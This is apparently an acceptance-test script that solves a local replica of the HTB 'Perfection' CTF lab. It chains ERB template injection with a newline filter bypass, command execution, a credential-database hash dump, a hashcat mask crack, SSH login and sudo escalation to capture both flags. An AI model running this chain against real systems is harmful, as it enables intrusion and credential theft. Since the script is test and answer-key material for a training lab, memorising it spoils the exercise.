#!/usr/bin/env python3
"""Independent HTTP + Hashcat + SSH acceptance for HTB Perfection."""
from __future__ import annotations

import os
import re
import subprocess
import sys
from pathlib import Path
from urllib.parse import urlencode
from urllib.request import Request, urlopen

ROOT = Path(__file__).resolve().parents[3]
BASE = os.environ.get("PERFECTION_BASE", "http://127.0.0.1:18080").rstrip("/")
SSH_PORT = os.environ.get("PERFECTION_SSH_PORT", "10022")
CHALLENGE_MODE = os.environ.get("PERFECTION_MODE", "linux")
if CHALLENGE_MODE not in {"web", "linux"}:
    raise SystemExit("PERFECTION_MODE must be web or linux")
USER_FLAG = (ROOT / "labs/perfection/flags/user.txt").read_text(encoding="utf-8").strip()
ROOT_FLAG = (ROOT / "labs/perfection/flags/root.txt").read_text(encoding="utf-8").strip()
FLAG_RE = re.compile(r"TTP\{[a-z2-7]{16}\}")


def request(path: str, data: dict[str, str] | None = None) -> str:
    url = BASE + path
    if data is None:
        req = Request(url)
    else:
        req = Request(
            url,
            data=urlencode(data).encode("utf-8"),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
    with urlopen(req, timeout=20) as response:
        return response.read().decode("utf-8", "replace")


def normal_form() -> dict[str, str]:
    return {
        "category1": "Mathematics", "grade1": "80", "weight1": "25",
        "category2": "Literature", "grade2": "100", "weight2": "55",
        "category3": "Physics", "grade3": "93", "weight3": "20",
        "category4": "N/A", "grade4": "0", "weight4": "0",
        "category5": "N/A", "grade5": "0", "weight5": "0",
    }


def ssti(expression: str) -> str:
    values = normal_form()
    values["category1"] = f"0xdf\n<%= {expression} %>"
    return request("/weighted-grade-calc", values)


def ssh(command: str, password: str, input_text: str | None = None) -> str:
    env = os.environ.copy()
    env["SSHPASS"] = password
    result = subprocess.run(
        [
            "sshpass", "-e", "ssh", "-p", SSH_PORT,
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "LogLevel=ERROR",
            "-o", "ConnectTimeout=10",
            "susan@127.0.0.1", command,
        ],
        input=input_text,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=env,
        timeout=20,
    )
    if result.returncode != 0:
        raise AssertionError(f"SSH command failed ({result.returncode}): {result.stderr[-500:]}")
    return result.stdout.strip()


def main() -> None:
    home = request("/")
    about = request("/about")
    calculator = request("/weighted-grade")
    css = request("/css/style.css")
    assert "Weighted Grade Calculator" in home
    assert "ABOUT US" in about
    assert 'name="category1"' in calculator
    assert "font-family" in css
    print("PASS: Home, About, calculator form and local CSS")

    normal = request("/weighted-grade-calc", normal_form())
    assert "Your total grade is 93%" in normal
    assert "Mathematics" in normal and "Literature" in normal
    print("PASS: normal five-row weighted grade calculation")

    invalid = normal_form()
    invalid["weight5"] = "10"
    assert "Weights do not add up to 100" in request("/weighted-grade-calc", invalid)
    print("PASS: invalid total weight is rejected")

    # The newline is accepted by Ruby's line-anchored category regex.
    # ERB is evaluated in the actual Sinatra process context as susan.
    expression_check = ssti("7 * 7")
    assert "49" in expression_check, "ERB expression was not evaluated"
    identity = ssti("IO.popen('id -un').read.strip")
    assert "susan" in identity, "The Sinatra process is not running as susan"

    user_response = ssti("File.read('/home/susan/user.txt').strip")
    assert USER_FLAG in user_response, "HTTP SSTI did not return the exact User Flag"
    print("PASS: newline-bypassed ERB SSTI returned the exact User Flag over HTTP", flush=True)
    if CHALLENGE_MODE == "web":
        print("ACCEPTANCE PASS: Weighted Grades completed from a clean target", flush=True)
        return

    mail = ssti("File.read('/var/mail/susan')")
    assert "firstname backwards" in mail
    assert "1,000,000,000" in mail

    query = (
        "IO.popen(%q{sqlite3 /home/susan/Migration/pupilpath_credentials.db "
        "\"SELECT password FROM users WHERE name='Susan Miller';\"}).read.strip"
    )
    hash_response = ssti(query)
    match = re.search(r"\b[a-f0-9]{64}\b", hash_response)
    assert match, "SSTI did not disclose Susan's SHA-256 hash"
    target_hash = match.group(0)

    # Real Hashcat SHA-256 mask attack. The deterministic CI hash uses a
    # short valid integer in the original policy range to keep CPU CI fast.
    hash_file = Path("/tmp/perfection-susan.hash")
    output_file = Path("/tmp/perfection-cracked.txt")
    hash_file.write_text(target_hash + "\n", encoding="ascii")
    output_file.unlink(missing_ok=True)
    try:
        subprocess.run(
            [
                "hashcat", "-m", "1400", "-a", "3",
                "--increment", "--increment-min", "13", "--increment-max", "21",
                "--potfile-disable", "--outfile-format", "2",
                "--outfile", str(output_file), str(hash_file),
                "susan_nasus_?d?d?d?d?d?d?d?d?d",
            ],
            check=True,
            timeout=120,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
    except subprocess.CalledProcessError as error:
        print(error.stdout or "Hashcat failed without captured output", file=sys.stderr)
        raise
    assert output_file.is_file(), "Hashcat did not write a recovered password"
    password = output_file.read_text(encoding="utf-8").strip().splitlines()[-1]
    assert re.fullmatch(r"susan_nasus_[0-9]{1,9}", password)
    print("PASS: Hashcat recovered the password from the disclosed SHA-256 hash and mail policy")

    actual_user = ssh("cat /home/susan/user.txt", password)
    assert actual_user == USER_FLAG
    sudo_list = ssh("sudo -S -p '' -l", password, input_text=password + "\n")
    assert re.search(r"\(ALL\s*:\s*ALL\)\s+ALL", sudo_list)
    actual_root = ssh(
        "sudo -S -p '' cat /root/root.txt",
        password,
        input_text=password + "\n",
    )
    assert actual_root == ROOT_FLAG and FLAG_RE.fullmatch(actual_root)
    print("PASS: recovered password authenticated over SSH and sudo returned the exact Root Flag", flush=True)
    print("ACCEPTANCE PASS: From Susan to Root completed from a clean target", flush=True)


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print(f"FAIL: {type(exc).__name__}: {exc}", file=sys.stderr)
        raise
